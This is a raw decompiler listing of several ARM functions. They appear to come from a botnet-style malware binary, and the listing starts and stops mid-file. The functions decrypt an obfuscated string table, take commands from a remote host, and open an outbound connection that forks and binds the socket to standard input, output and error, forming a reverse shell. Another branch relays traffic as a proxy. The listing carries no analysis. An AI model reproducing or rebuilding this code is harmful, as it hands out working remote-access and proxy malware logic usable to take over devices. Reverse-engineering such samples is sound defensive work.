    DAT_00086878 = uVar7 ^ DAT_00086870 << 0x11;
    uVar5 = DAT_00086870 ^ DAT_00086880;
    uVar6 = DAT_00086874 ^ DAT_00086884;
    DAT_0008687c = uVar8 ^ (DAT_00086874 << 0x11 | DAT_00086870 >> 0xf);
    bVar9 = CARRY4(DAT_00086880,DAT_00086868);
    iVar4 = DAT_00086880 + DAT_00086868;
    iVar1 = DAT_00086884 + DAT_0008686c;
    DAT_00086868 = uVar5 ^ DAT_00086868;
    DAT_0008686c = uVar6 ^ DAT_0008686c;
    DAT_00086870 = uVar7 ^ DAT_00086870;
    DAT_00086874 = uVar8 ^ DAT_00086874;
    DAT_00086880 = uVar6 << 0xd | uVar5 >> 0x13;
    DAT_00086884 = uVar5 << 0xd | uVar6 >> 0x13;
    FUN_00037430(iVar4,iVar1 + (uint)bVar9,local_2c,0);
    *param_1 = *(undefined4 *)(iVar2 + extraout_r2 * 4);
  }
  else if (local_30 == 0) {
    return iVar3 == 0;
  }
  thunk_FUN_0005ae1c(iVar2);
  return iVar3 == 0;
}


// ---------------------------------------------------------
// Function: FUN_00038c08 @ 00038c08
// ---------------------------------------------------------

void FUN_00038c08(undefined4 *param_1)

{
  char cVar1;
  undefined2 uVar2;
  int iVar3;
  int iVar4;
  uint uVar5;
  int iVar6;
  int iVar7;
  undefined4 *puVar8;
  char *pcVar9;
  undefined4 *puVar10;
  undefined4 uVar11;
  uint uVar12;
  int iVar13;
  undefined4 *puVar14;
  char *pcVar15;
  undefined4 local_134;
  undefined4 local_130;
  undefined4 local_12c;
  undefined4 local_128;
  undefined4 local_124;
  uint local_30;
  undefined4 local_2c;
  undefined4 local_28;
  
  uVar2 = *(undefined2 *)(param_1 + 1);
  uVar11 = *param_1;
  iVar3 = FUN_0005d44c(2,1,0);
  iVar13 = -1;
  if (iVar3 < 0) goto LAB_00038ee4;
  local_124 = 0;
  local_128 = 0;
  local_130 = CONCAT22(local_130._2_2_,2);
  uVar2 = FUN_0005d1a8(uVar2);
  local_130 = CONCAT22(uVar2,(undefined2)local_130);
  local_12c = uVar11;
  iVar4 = FUN_0005d0ec(iVar3,&local_130);
  if (iVar4 < 0) goto LAB_00038ee4;
  uVar5 = FUN_0005d1a0(param_1[2]);
  local_130 = uVar5 << 0x18 | (uVar5 >> 8 & 0xff) << 0x10 | (uVar5 >> 0x10 & 0xff) << 8 |
              uVar5 >> 0x18;
  iVar4 = FUN_0005d2e8(iVar3,&local_130,4);
  iVar13 = iVar3;
  if (iVar4 < 1) goto LAB_00038ee4;
  local_2c = 0;
  iVar4 = FUN_00062fdc(iVar3,&local_2c,4);
  if (((iVar4 < 1) || (iVar4 = FUN_0005d278(local_2c), iVar4 - 0x2001U < 0xffffe000)) ||
     (iVar6 = thunk_FUN_0005b8cc(iVar4), iVar6 == 0)) goto LAB_00038ee4;
  iVar7 = FUN_00062fdc(iVar3,iVar6,iVar4);
  if ((iVar7 == iVar4) &&
     (puVar8 = (undefined4 *)thunk_FUN_0005b8cc(0xc), puVar8 != (undefined4 *)0x0)) {
    puVar8[2] = iVar4;
    *puVar8 = 0;
    pcVar9 = (char *)thunk_FUN_0005b8cc(iVar4);
    puVar8[1] = pcVar9;
    if (pcVar9 != (char *)0x0) {
      FUN_00036ed0(pcVar9,iVar6,iVar4);
      uVar5 = iVar4 - 1;
      pcVar15 = pcVar9 + 1;
      cVar1 = *pcVar9;
      puVar8[2] = uVar5;
      *puVar8 = pcVar15;
      if (uVar5 < 2) {
        uVar12 = 0;
        local_134 = 0;
      }
      else {
        uVar2 = *(undefined2 *)(pcVar9 + 1);
        uVar5 = iVar4 - 3;
        pcVar15 = pcVar9 + 3;
        puVar8[2] = uVar5;
        *puVar8 = pcVar15;
        local_134 = FUN_0005d280(uVar2);
        if (uVar5 < 2) {
          uVar12 = 0;
        }
        else {
          uVar2 = *(undefined2 *)(pcVar9 + 3);
          uVar5 = iVar4 - 5;
          pcVar15 = pcVar9 + 5;
          puVar8[2] = uVar5;
          *puVar8 = pcVar15;
          uVar12 = FUN_0005d280(uVar2);
        }
      }
      puVar14 = (undefined4 *)0x0;
      if (0x1fff < uVar12) {
        uVar12 = 0x2000;
      }
      if (cVar1 == '\x01') {
        uVar11 = 0;
        if (3 < uVar5) {
          uVar11 = *(undefined4 *)pcVar15;
          puVar8[2] = uVar5 - 4;
          *puVar8 = pcVar15 + 4;
          uVar11 = FUN_0005d278(uVar11);
        }
        local_28 = FUN_0005d1a0(uVar11);
LAB_00038e70:
        puVar10 = (undefined4 *)thunk_FUN_0005b8cc(uVar12);
        puVar14 = (undefined4 *)0x0;
        if ((puVar10 != (undefined4 *)0x0) &&
           (iVar4 = FUN_00038a80(local_28,local_134), puVar14 = puVar10, -1 < iVar4)) {
          FUN_00038930(iVar3,iVar4,puVar10,uVar12);
        }
      }
      else if (cVar1 == '\x02') {
        local_30 = 0;
        iVar4 = FUN_00038ef4(puVar8,&local_30);
        uVar5 = local_30;
        if ((iVar4 != 0) && (local_30 < 0x100)) {
          FUN_00036ed0(&local_130,iVar4,local_30);
          *(undefined1 *)((int)&local_130 + uVar5) = 0;
          iVar4 = FUN_00038b00(&local_28,&local_130);
          if (iVar4 != 0) goto LAB_00038e70;
        }
      }
      thunk_FUN_0005ae1c(puVar8[1]);
      thunk_FUN_0005ae1c(puVar8);
      puVar8 = puVar14;
      if (puVar14 == (undefined4 *)0x0) goto LAB_00038ed8;
    }
    thunk_FUN_0005ae1c(puVar8);
  }
LAB_00038ed8:
  thunk_FUN_0005ae1c(iVar6);
LAB_00038ee4:
  FUN_00062d9c(iVar13);
  return;
}


// ---------------------------------------------------------
// Function: FUN_00038ef4 @ 00038ef4
// ---------------------------------------------------------

undefined4 * FUN_00038ef4(int *param_1,uint *param_2)

{
  undefined4 uVar1;
  uint uVar2;
  uint uVar3;
  undefined4 *puVar4;
  undefined4 *puVar5;
  
  puVar4 = (undefined4 *)0x0;
  if (3 < (uint)param_1[2]) {
    uVar3 = param_1[2] - 4;
    puVar5 = (undefined4 *)*param_1 + 1;
    uVar1 = *(undefined4 *)*param_1;
    param_1[2] = uVar3;
    *param_1 = (int)puVar5;
    uVar2 = FUN_0005d278(uVar1);
    if (uVar2 <= uVar3) {
      *param_1 = (int)puVar5 + uVar2;
      param_1[2] = uVar3 - uVar2;
      puVar4 = puVar5;
      if (param_2 != (uint *)0x0) {
        *param_2 = uVar2;
      }
    }
  }
  return puVar4;
}


// ---------------------------------------------------------
// Function: FUN_00038f54 @ 00038f54
// ---------------------------------------------------------

void FUN_00038f54(undefined4 param_1,undefined4 *param_2)

{
  undefined2 uVar1;
  int iVar2;
  uint uVar3;
  undefined4 uVar4;
  uint uVar5;
  undefined4 *puVar6;
  undefined4 local_2c;
  undefined2 local_28;
  undefined4 local_24;
  
  if (param_2 == (undefined4 *)0x0) {
    uVar1 = 0;
    local_2c = FUN_0005d1a0(0);
    local_24 = local_2c;
  }
  else {
    uVar5 = param_2[2];
    if (uVar5 < 4) {
      uVar4 = 0;
      local_24 = FUN_0005d1a0(0);
      uVar3 = uVar5;
    }
    else {
      puVar6 = (undefined4 *)*param_2;
      uVar3 = uVar5 - 4;
      uVar4 = *puVar6;
      param_2[2] = uVar3;
      *param_2 = puVar6 + 1;
      FUN_0005d278(uVar4);
      local_24 = FUN_0005d1a0();
      uVar4 = 0;
      if (3 < uVar3) {
        uVar4 = puVar6[1];
        uVar3 = uVar5 - 8;
        param_2[2] = uVar3;
        *param_2 = puVar6 + 2;
        uVar4 = FUN_0005d278(uVar4);
      }
    }
    local_2c = FUN_0005d1a0(uVar4);
    uVar1 = 0;
    if (1 < uVar3) {
      uVar1 = *(undefined2 *)*param_2;
      param_2[2] = uVar3 - 2;
      *param_2 = (undefined2 *)*param_2 + 1;
      uVar1 = FUN_0005d280(uVar1);
    }
  }
  local_28 = uVar1;
  iVar2 = FUN_0005d5d4();
  if (iVar2 != 0) {
    return;
  }
  FUN_00038c08(&local_2c);
  FUN_0005a88c(0);
  FUN_00060528();
  software_interrupt(0);
  do {
    software_interrupt(0);
  } while( true );
}


// ---------------------------------------------------------
// Function: FUN_0003905c @ 0003905c
// ---------------------------------------------------------

void FUN_0003905c(int param_1)

{
  ushort uVar1;
  undefined4 *puVar2;
  undefined4 uVar3;
  undefined4 uVar4;
  
  uVar1 = *(ushort *)(param_1 + 0x6e);
  if (uVar1 != 0) {
    uVar3 = *(undefined4 *)(param_1 + 0x68);
    puVar2 = (undefined4 *)thunk_FUN_0005b8cc(uVar1);
    if (puVar2 == (undefined4 *)0x0) {
      return;
    }
    FUN_00036ed0(puVar2,uVar3,uVar1);
    if (uVar1 < 6) {
      thunk_FUN_0005ae1c(puVar2);
      return;
    }
    uVar4 = *puVar2;
    uVar3 = 0;
    if ((uVar1 & 0xfffe) != 4) {
      uVar3 = FUN_0005d280(*(undefined2 *)(puVar2 + 1));
    }
    thunk_FUN_0005ae1c(puVar2);
    if (0 < DAT_00083158) {
      FUN_0005dc74();
      DAT_00083158 = -1;
    }
    DAT_00083158 = FUN_0005d5d4();
    if (DAT_00083158 == 0) {
      uVar4 = FUN_0005d278(uVar4);
      FUN_0003911c(uVar4,uVar3);
      FUN_0005a88c(0);
      FUN_00060528();
      software_interrupt(0);
      do {
        software_interrupt(0);
      } while( true );
    }
  }
  return;
}


// ---------------------------------------------------------
// Function: FUN_0003911c @ 0003911c
// ---------------------------------------------------------

void FUN_0003911c(undefined4 param_1,undefined4 param_2)

{
  int iVar1;
  uint uVar2;
  int iVar3;
  int *piVar4;
  int iVar5;
  undefined4 uVar6;
  undefined4 local_458;
  int local_454 [256];
  int local_54;
  uint local_50;
  undefined4 local_4c;
  uint local_48;
  undefined4 local_44;
  undefined4 local_40;
  int local_3c [2];
  undefined2 local_34;
  undefined2 local_32;
  undefined4 local_30;
  undefined4 local_2c;
  undefined4 local_28;
  
  iVar1 = FUN_0005d44c(2,1,0);
  if (-1 < iVar1) {
    local_34 = 2;
    local_32 = FUN_0005d1a8(param_2);
    local_30 = FUN_0005d1a0(param_1);
    local_28 = 0;
    local_2c = 0;
    uVar2 = FUN_0005a8bc(iVar1,3,0);
    iVar3 = FUN_0005a8bc(iVar1,4,uVar2 | 0x800);
    if ((iVar3 != -1 && iVar3 + 1 < 0 == SCARRY4(iVar3,1)) &&
       ((iVar3 = FUN_0005d0ec(iVar1,&local_34), iVar3 != -1 && iVar3 + 1 < 0 == SCARRY4(iVar3,1) ||
        (piVar4 = (int *)FUN_0005a858(), *piVar4 == 0x73)))) {
      local_3c[1] = 4;
      local_3c[0] = iVar1;
      iVar3 = FUN_0005daa4(local_3c,1,10000);
      if (0 < iVar3) {
        local_454[0] = 0;
        local_54 = 4;
        iVar3 = FUN_0005d154(iVar1,local_454,&local_54);
        if ((((-1 < iVar3) && (local_454[0] == 0)) &&
            (iVar3 = FUN_00063100(iVar1,"\r\n",2), iVar3 == 2)) &&
           (iVar3 = FUN_0005ce5c(&local_40,&local_44),
           iVar3 != -1 && iVar3 + 1 < 0 == SCARRY4(iVar3,1))) {
          iVar3 = FUN_0005d5d4();
          if (iVar3 == -1 || iVar3 + 1 < 0 != SCARRY4(iVar3,1)) {
            FUN_00062d9c(local_40);
          }
          else {
            if (iVar3 == 0) {
              FUN_00062d9c(local_40);
              FUN_00063040();
              FUN_0005cbdc(local_44,0x540e,0);
              FUN_00062de0(local_44,0);
              FUN_00062de0(local_44,1);
              FUN_00062de0(local_44,2);
              FUN_00062d9c(local_44);
              FUN_00062d9c(iVar1);
              piVar4 = (int *)FUN_00039de0(6);
              if (piVar4 == (int *)0x0) {
                software_interrupt(0);
                do {
                  software_interrupt(0);
                } while( true );
              }
              if (0 < piVar4[1]) {
                iVar1 = 0;
                do {
                  iVar3 = FUN_00062d74(*(undefined4 *)(*piVar4 + iVar1 * 4),1);
                  if (iVar3 == 0) {
                    uVar6 = *(undefined4 *)(*piVar4 + iVar1 * 4);
                    FUN_0005d4c0(uVar6,uVar6,0);
                    break;
                  }
                  iVar1 = iVar1 + 1;
                } while (iVar1 < piVar4[1]);
              }
              FUN_00051d84(piVar4);
              FUN_0005a88c(1);
              FUN_00060528();
              software_interrupt(0);
              do {
                software_interrupt(0);
              } while( true );
            }
            FUN_00062d9c(local_44);
            uVar2 = FUN_0005a8bc(local_40,3,0);
            FUN_0005a8bc(local_40,4,uVar2 | 0x800);
            uVar2 = FUN_0005a8bc(iVar1,3,0);
            FUN_0005a8bc(iVar1,4,uVar2 | 0x800);
            local_458 = 0;
            local_48 = 1;
            local_4c = local_40;
            local_50 = 1;
            local_54 = iVar1;
            do {
              while( true ) {
                iVar5 = FUN_0005da6c(iVar3,&local_458);
                local_44 = local_40;
                if (iVar5 == iVar3) goto LAB_000393c4;
                iVar5 = FUN_0005daa4(&local_54,2,1000);
                if (iVar5 == -1 || iVar5 + 1 < 0 != SCARRY4(iVar5,1)) break;
                if ((iVar5 != 0) &&
                   ((((local_50 & 0x10000) != 0 &&
                     ((iVar5 = FUN_00062fdc(iVar1,local_454,0x400), iVar5 < 1 ||
                      (iVar5 = FUN_00063100(local_40,local_454,iVar5), iVar5 < 1)))) ||
                    (((local_48 & 0x10000) != 0 &&
                     ((iVar5 = FUN_00062fdc(local_40,local_454,0x400), iVar5 < 1 ||
                      (iVar5 = FUN_00063100(iVar1,local_454,iVar5), iVar5 < 1))))))))
                goto LAB_000393c4;
              }
              piVar4 = (int *)FUN_0005a858();
            } while (*piVar4 == 4);
          }
LAB_000393c4:
          FUN_00062d9c(local_44);
        }
      }
    }
    FUN_00062d9c(iVar1);
  }
  return;
}


// ---------------------------------------------------------
// Function: FUN_000394c0 @ 000394c0
// ---------------------------------------------------------

void FUN_000394c0(undefined8 *param_1)

{
  byte bVar1;
  undefined1 uVar2;
  undefined8 uVar3;
  undefined8 uVar4;
  undefined8 uVar5;
  undefined8 uVar6;
  undefined8 uVar7;
  undefined8 uVar8;
  undefined8 uVar9;
  undefined8 uVar10;
  undefined8 uVar11;
  undefined8 uVar12;
  undefined8 uVar13;
  undefined8 uVar14;
  undefined8 uVar15;
  undefined8 uVar16;
  undefined8 uVar17;
  undefined8 uVar18;
  undefined8 uVar19;
  undefined8 uVar20;
  undefined8 uVar21;
  uint uVar22;
  uint uVar23;
  uint uVar24;
  int iVar25;
  uint uVar26;
  uint uVar27;
  
  uVar21 = DAT_00039828;
  uVar20 = DAT_00039820;
  uVar19 = DAT_00039818;
  uVar18 = DAT_00039810;
  uVar17 = DAT_00039808;
  uVar16 = DAT_00039800;
  uVar15 = DAT_000397f8;
  uVar14 = DAT_000397f0;
  uVar13 = DAT_000397e8;
  uVar12 = DAT_000397e0;
  uVar11 = DAT_000397d8;
  uVar10 = DAT_000397d0;
  uVar9 = DAT_000397c8;
  uVar8 = DAT_000397c0;
  uVar7 = DAT_000397b8;
  uVar6 = DAT_000397b0;
  uVar5 = DAT_000397a8;
  uVar4 = DAT_000397a0;
  uVar3 = DAT_00039798;
  *param_1 = DAT_00039790;
  param_1[1] = uVar3;
  param_1[2] = uVar4;
  param_1[3] = uVar5;
  uVar4 = DAT_00039838;
  uVar3 = DAT_00039830;
  param_1[4] = uVar6;
  param_1[5] = uVar7;
  uVar6 = DAT_00039848;
  uVar5 = DAT_00039840;
  param_1[6] = uVar8;
  param_1[7] = uVar9;
  uVar8 = DAT_00039858;
  uVar7 = DAT_00039850;
  param_1[8] = uVar10;
  param_1[9] = uVar11;
  uVar10 = DAT_00039868;
  uVar9 = DAT_00039860;
  param_1[10] = uVar12;
  param_1[0xb] = uVar13;
  uVar12 = DAT_00039878;
  uVar11 = DAT_00039870;
  param_1[0xc] = uVar14;
  param_1[0xd] = uVar15;
  uVar14 = DAT_00039888;
  uVar13 = DAT_00039880;
  param_1[0xe] = uVar16;
  param_1[0xf] = uVar17;
  param_1[0x10] = uVar18;
  param_1[0x11] = uVar19;
  param_1[0x12] = uVar20;
  param_1[0x13] = uVar21;
  param_1[0x14] = uVar3;
  param_1[0x15] = uVar4;
  param_1[0x16] = uVar5;
  param_1[0x17] = uVar6;
  param_1[0x18] = uVar7;
  param_1[0x19] = uVar8;
  param_1[0x1a] = uVar9;
  param_1[0x1b] = uVar10;
  param_1[0x1c] = uVar11;
  param_1[0x1d] = uVar12;
  uVar4 = DAT_00039898;
  uVar3 = DAT_00039890;
  uVar23 = 0;
  param_1[0x1e] = uVar13;
  param_1[0x1f] = uVar14;
  param_1[0x20] = uVar3;
  param_1[0x21] = uVar4;
  uVar22 = 0;
  do {
    bVar1 = *(byte *)((int)param_1 + uVar23);
    uVar22 = uVar22 + bVar1 +
             (*(uint *)((int)param_1 + (uVar23 & 3) * 4 + 0x100) >> (uVar23 & 0x1f)) & 0xff;
    *(undefined1 *)((int)param_1 + uVar23) = *(undefined1 *)((int)param_1 + uVar22);
    uVar23 = uVar23 + 1;
    *(byte *)((int)param_1 + uVar22) = bVar1;
  } while (uVar23 != 0x100);
  uVar23 = 0xe0a4cbd6;
  uVar24 = 0;
  do {
    uVar23 = uVar23 * 0x41c64e6d + 0x3039;
    bVar1 = *(byte *)((int)param_1 + uVar24);
    uVar26 = (uint)bVar1 ^ *(uint *)((int)param_1 + (uVar24 & 3) * 4 + 0x100) ^ uVar23;
    uVar2 = (undefined1)uVar26;
    *(undefined1 *)((int)param_1 + uVar24) = uVar2;
    uVar22 = uVar26 + uVar22 + (uVar23 * bVar1 >> 0x18) & 0xff;
    *(undefined1 *)((int)param_1 + uVar24) = *(undefined1 *)((int)param_1 + uVar22);
    uVar24 = uVar24 + 1;
    *(undefined1 *)((int)param_1 + uVar22) = uVar2;
  } while (uVar24 != 0x100);
  uVar24 = 0;
  do {
    uVar23 = uVar23 * 0x41c64e6d + 0x3039;
    bVar1 = *(byte *)((int)param_1 + uVar24);
    uVar27 = uVar24 + 1;
    uVar26 = (uint)bVar1 ^ *(uint *)((int)param_1 + (uVar27 & 3) * 4 + 0x100) ^ uVar23;
    uVar2 = (undefined1)uVar26;
    *(undefined1 *)((int)param_1 + uVar24) = uVar2;
    uVar22 = uVar26 + uVar22 + (uVar23 * bVar1 >> 0x18) & 0xff;
    *(undefined1 *)((int)param_1 + uVar24) = *(undefined1 *)((int)param_1 + uVar22);
    *(undefined1 *)((int)param_1 + uVar22) = uVar2;
    uVar24 = uVar27;
  } while (uVar27 != 0x100);
  uVar24 = 0;
  do {
    uVar23 = uVar23 * 0x41c64e6d + 0x3039;
    bVar1 = *(byte *)((int)param_1 + uVar24);
    uVar26 = (uint)bVar1 ^ *(uint *)((int)param_1 + (uVar24 & 3 ^ 2) * 4 + 0x100) ^ uVar23;
    uVar2 = (undefined1)uVar26;
    *(undefined1 *)((int)param_1 + uVar24) = uVar2;
    uVar22 = uVar26 + uVar22 + (uVar23 * bVar1 >> 0x18) & 0xff;
    *(undefined1 *)((int)param_1 + uVar24) = *(undefined1 *)((int)param_1 + uVar22);
    uVar24 = uVar24 + 1;
    *(undefined1 *)((int)param_1 + uVar22) = uVar2;
  } while (uVar24 != 0x100);
  iVar25 = 0;
  do {
    uVar23 = uVar23 * 0x41c64e6d + 0x3039;
    bVar1 = *(byte *)((int)param_1 + iVar25);
    uVar24 = (uint)bVar1 ^ *(uint *)((int)param_1 + (iVar25 - 1U & 3) * 4 + 0x100) ^ uVar23;
    uVar2 = (undefined1)uVar24;
    *(undefined1 *)((int)param_1 + iVar25) = uVar2;
    uVar22 = uVar24 + uVar22 + (uVar23 * bVar1 >> 0x18) & 0xff;
    *(undefined1 *)((int)param_1 + iVar25) = *(undefined1 *)((int)param_1 + uVar22);
    iVar25 = iVar25 + 1;
    *(undefined1 *)((int)param_1 + uVar22) = uVar2;
  } while (iVar25 != 0x100);
  uVar24 = 0;
  do {
    uVar23 = uVar23 * 0x41c64e6d + 0x3039;
    bVar1 = *(byte *)((int)param_1 + uVar24);
    uVar26 = (uint)bVar1 ^ *(uint *)((int)param_1 + (uVar24 & 3) * 4 + 0x100) ^ uVar23;
    uVar2 = (undefined1)uVar26;
    *(undefined1 *)((int)param_1 + uVar24) = uVar2;
    uVar22 = uVar26 + uVar22 + (uVar23 * bVar1 >> 0x18) & 0xff;
    *(undefined1 *)((int)param_1 + uVar24) = *(undefined1 *)((int)param_1 + uVar22);
    uVar24 = uVar24 + 1;
    *(undefined1 *)((int)param_1 + uVar22) = uVar2;
  } while (uVar24 != 0x100);
  return;
}


// ---------------------------------------------------------
// Function: FUN_000398a0 @ 000398a0
// ---------------------------------------------------------

void FUN_000398a0(int param_1,undefined4 param_2)

{
  thunk_FUN_0005ae1c(param_2);
  thunk_FUN_0005ae1c(*(undefined4 *)(param_1 + 4));
  thunk_FUN_0005ae1c(param_1);
  return;
}


// ---------------------------------------------------------
// Function: FUN_000398c4 @ 000398c4
// ---------------------------------------------------------

void FUN_000398c4(int param_1)

{
  short sVar1;
  byte bVar2;
  byte bVar3;
  uint uVar4;
  uint uVar5;
  char *pcVar6;
  uint uVar7;
  int iVar8;
  byte bVar9;
  undefined4 *puVar10;
  char cVar11;
  byte *pbVar12;
  uint uVar13;
  undefined1 auStack_238 [272];
  byte abStack_128 [260];
  
  iVar8 = DAT_000867ec;
  pcVar6 = (char *)(DAT_000867ec + param_1 * 8 + 6);
  if (*pcVar6 != '\0') {
    return;
  }
  FUN_00039a00(auStack_238);
  puVar10 = (undefined4 *)(iVar8 + param_1 * 8);
  pbVar12 = (byte *)*puVar10;
  uVar13 = (uint)*(ushort *)(puVar10 + 1);
  FUN_00036ed0(abStack_128,auStack_238,0x100);
  if (uVar13 != 0) {
    iVar8 = 0;
    bVar9 = 0;
    cVar11 = '\0';
    uVar4 = 1;
    do {
      iVar8 = (iVar8 + 1) % 0x100;
      bVar2 = abStack_128[iVar8];
      bVar9 = bVar2 + bVar9;
      sVar1 = (short)iVar8 + (ushort)bVar9;
      sVar1 = sVar1 - (sVar1 + ((ushort)(sVar1 >> 0xf) >> 7 & 0xff) & 0xff00);
      bVar3 = abStack_128[sVar1];
      abStack_128[iVar8] = abStack_128[bVar9];
      cVar11 = bVar3 + cVar11;
      abStack_128[bVar9] = bVar2;
      uVar5 = (uVar4 >> 0x1f | uVar4 << 1) ^ 0xd800a4;
      if (-1 < (int)uVar4) {
        uVar5 = uVar4 >> 0x1f | uVar4 << 1;
      }
      uVar4 = uVar5;
      uVar13 = uVar13 - 1;
      uVar5 = abStack_128
              [(uint)abStack_128[(byte)(cVar11 + bVar9)] + (uint)abStack_128[sVar1] & 0xff] ^ uVar4;
      uVar7 = uVar5 & 0xff;
      *pbVar12 = *pbVar12 ^ (byte)(uVar7 >> 4) ^ ((byte)(uVar5 << 3) | (byte)(uVar7 >> 5));
      pbVar12 = pbVar12 + 1;
    } while (uVar13 != 0);
  }
  *pcVar6 = '\x01';
  return;
}


// ---------------------------------------------------------
// Function: FUN_00039a00 @ 00039a00
// ---------------------------------------------------------

void FUN_00039a00(undefined8 *param_1)

{
  byte bVar1;
  undefined1 uVar2;
  undefined8 uVar3;
  undefined8 uVar4;
  undefined8 uVar5;
  undefined8 uVar6;
  undefined8 uVar7;
  undefined8 uVar8;
  undefined8 uVar9;
  undefined8 uVar10;
  undefined8 uVar11;
  undefined8 uVar12;
  undefined8 uVar13;
  undefined8 uVar14;
  undefined8 uVar15;
  undefined8 uVar16;
  undefined8 uVar17;
  undefined8 uVar18;
  undefined8 uVar19;
  undefined8 uVar20;
  undefined8 uVar21;
  uint uVar22;
  uint uVar23;
  uint uVar24;
  int iVar25;
  uint uVar26;
  uint uVar27;
  
  uVar21 = DAT_00039d68;
  uVar20 = DAT_00039d60;
  uVar19 = DAT_00039d58;
  uVar18 = DAT_00039d50;
  uVar17 = DAT_00039d48;
  uVar16 = DAT_00039d40;
  uVar15 = DAT_00039d38;
  uVar14 = DAT_00039d30;
  uVar13 = DAT_00039d28;
  uVar12 = DAT_00039d20;
  uVar11 = DAT_00039d18;
  uVar10 = DAT_00039d10;
  uVar9 = DAT_00039d08;
  uVar8 = DAT_00039d00;
  uVar7 = DAT_00039cf8;
  uVar6 = DAT_00039cf0;
  uVar5 = DAT_00039ce8;
  uVar4 = DAT_00039ce0;
  uVar3 = DAT_00039cd8;
  *param_1 = DAT_00039cd0;
  param_1[1] = uVar3;
  param_1[2] = uVar4;
  param_1[3] = uVar5;
  uVar4 = DAT_00039d78;
  uVar3 = DAT_00039d70;
  param_1[4] = uVar6;
  param_1[5] = uVar7;
  uVar6 = DAT_00039d88;
  uVar5 = DAT_00039d80;
  param_1[6] = uVar8;
  param_1[7] = uVar9;
  uVar8 = DAT_00039d98;
  uVar7 = DAT_00039d90;
  param_1[8] = uVar10;
  param_1[9] = uVar11;
  uVar10 = DAT_00039da8;
  uVar9 = DAT_00039da0;
  param_1[10] = uVar12;
  param_1[0xb] = uVar13;
  uVar12 = DAT_00039db8;
  uVar11 = DAT_00039db0;
  param_1[0xc] = uVar14;
  param_1[0xd] = uVar15;
  uVar14 = DAT_00039dc8;
  uVar13 = DAT_00039dc0;
  param_1[0xe] = uVar16;
  param_1[0xf] = uVar17;
  param_1[0x10] = uVar18;
  param_1[0x11] = uVar19;
  param_1[0x12] = uVar20;
  param_1[0x13] = uVar21;
  param_1[0x14] = uVar3;
  param_1[0x15] = uVar4;
  param_1[0x16] = uVar5;
  param_1[0x17] = uVar6;
  param_1[0x18] = uVar7;
  param_1[0x19] = uVar8;
  param_1[0x1a] = uVar9;
  param_1[0x1b] = uVar10;
  param_1[0x1c] = uVar11;
  param_1[0x1d] = uVar12;
  uVar4 = DAT_00039dd8;
  uVar3 = DAT_00039dd0;
  uVar23 = 0;
  param_1[0x1e] = uVar13;
  param_1[0x1f] = uVar14;
  param_1[0x20] = uVar3;
  param_1[0x21] = uVar4;
  uVar22 = 0;
  do {
    bVar1 = *(byte *)((int)param_1 + uVar23);
    uVar22 = uVar22 + bVar1 +
             (*(uint *)((int)param_1 + (uVar23 & 3) * 4 + 0x100) >> (uVar23 & 0x1f)) & 0xff;
    *(undefined1 *)((int)param_1 + uVar23) = *(undefined1 *)((int)param_1 + uVar22);
    uVar23 = uVar23 + 1;
    *(byte *)((int)param_1 + uVar22) = bVar1;
  } while (uVar23 != 0x100);
  uVar23 = 0xe0a4cbd6;
  uVar24 = 0;
  do {
    uVar23 = uVar23 * 0x41c64e6d + 0x3039;
    bVar1 = *(byte *)((int)param_1 + uVar24);
    uVar26 = (uint)bVar1 ^ *(uint *)((int)param_1 + (uVar24 & 3) * 4 + 0x100) ^ uVar23;
    uVar2 = (undefined1)uVar26;
    *(undefined1 *)((int)param_1 + uVar24) = uVar2;
    uVar22 = uVar26 + uVar22 + (uVar23 * bVar1 >> 0x18) & 0xff;
    *(undefined1 *)((int)param_1 + uVar24) = *(undefined1 *)((int)param_1 + uVar22);
    uVar24 = uVar24 + 1;
    *(undefined1 *)((int)param_1 + uVar22) = uVar2;
  } while (uVar24 != 0x100);
  uVar24 = 0;
  do {
    uVar23 = uVar23 * 0x41c64e6d + 0x3039;
    bVar1 = *(byte *)((int)param_1 + uVar24);
    uVar27 = uVar24 + 1;
    uVar26 = (uint)bVar1 ^ *(uint *)((int)param_1 + (uVar27 & 3) * 4 + 0x100) ^ uVar23;
    uVar2 = (undefined1)uVar26;
    *(undefined1 *)((int)param_1 + uVar24) = uVar2;
    uVar22 = uVar26 + uVar22 + (uVar23 * bVar1 >> 0x18) & 0xff;
    *(undefined1 *)((int)param_1 + uVar24) = *(undefined1 *)((int)param_1 + uVar22);
    *(undefined1 *)((int)param_1 + uVar22) = uVar2;
    uVar24 = uVar27;
  } while (uVar27 != 0x100);
  uVar24 = 0;
  do {
    uVar23 = uVar23 * 0x41c64e6d + 0x3039;
    bVar1 = *(byte *)((int)param_1 + uVar24);
    uVar26 = (uint)bVar1 ^ *(uint *)((int)param_1 + (uVar24 & 3 ^ 2) * 4 + 0x100) ^ uVar23;
    uVar2 = (undefined1)uVar26;
    *(undefined1 *)((int)param_1 + uVar24) = uVar2;
    uVar22 = uVar26 + uVar22 + (uVar23 * bVar1 >> 0x18) & 0xff;
    *(undefined1 *)((int)param_1 + uVar24) = *(undefined1 *)((int)param_1 + uVar22);
    uVar24 = uVar24 + 1;
    *(undefined1 *)((int)param_1 + uVar22) = uVar2;
  } while (uVar24 != 0x100);
  iVar25 = 0;
  do {
    uVar23 = uVar23 * 0x41c64e6d + 0x3039;
    bVar1 = *(byte *)((int)param_1 + iVar25);
    uVar24 = (uint)bVar1 ^ *(uint *)((int)param_1 + (iVar25 - 1U & 3) * 4 + 0x100) ^ uVar23;
    uVar2 = (undefined1)uVar24;
    *(undefined1 *)((int)param_1 + iVar25) = uVar2;
    uVar22 = uVar24 + uVar22 + (uVar23 * bVar1 >> 0x18) & 0xff;
    *(undefined1 *)((int)param_1 + iVar25) = *(undefined1 *)((int)param_1 + uVar22);
    iVar25 = iVar25 + 1;
    *(undefined1 *)((int)param_1 + uVar22) = uVar2;
  } while (iVar25 != 0x100);
  uVar24 = 0;
  do {
    uVar23 = uVar23 * 0x41c64e6d + 0x3039;
    bVar1 = *(byte *)((int)param_1 + uVar24);
    uVar26 = (uint)bVar1 ^ *(uint *)((int)param_1 + (uVar24 & 3) * 4 + 0x100) ^ uVar23;
    uVar2 = (undefined1)uVar26;
    *(undefined1 *)((int)param_1 + uVar24) = uVar2;
    uVar22 = uVar26 + uVar22 + (uVar23 * bVar1 >> 0x18) & 0xff;
    *(undefined1 *)((int)param_1 + uVar24) = *(undefined1 *)((int)param_1 + uVar22);
    uVar24 = uVar24 + 1;
    *(undefined1 *)((int)param_1 + uVar22) = uVar2;
  } while (uVar24 != 0x100);
  return;
}


// ---------------------------------------------------------
// Function: FUN_00039de0 @ 00039de0
// ---------------------------------------------------------

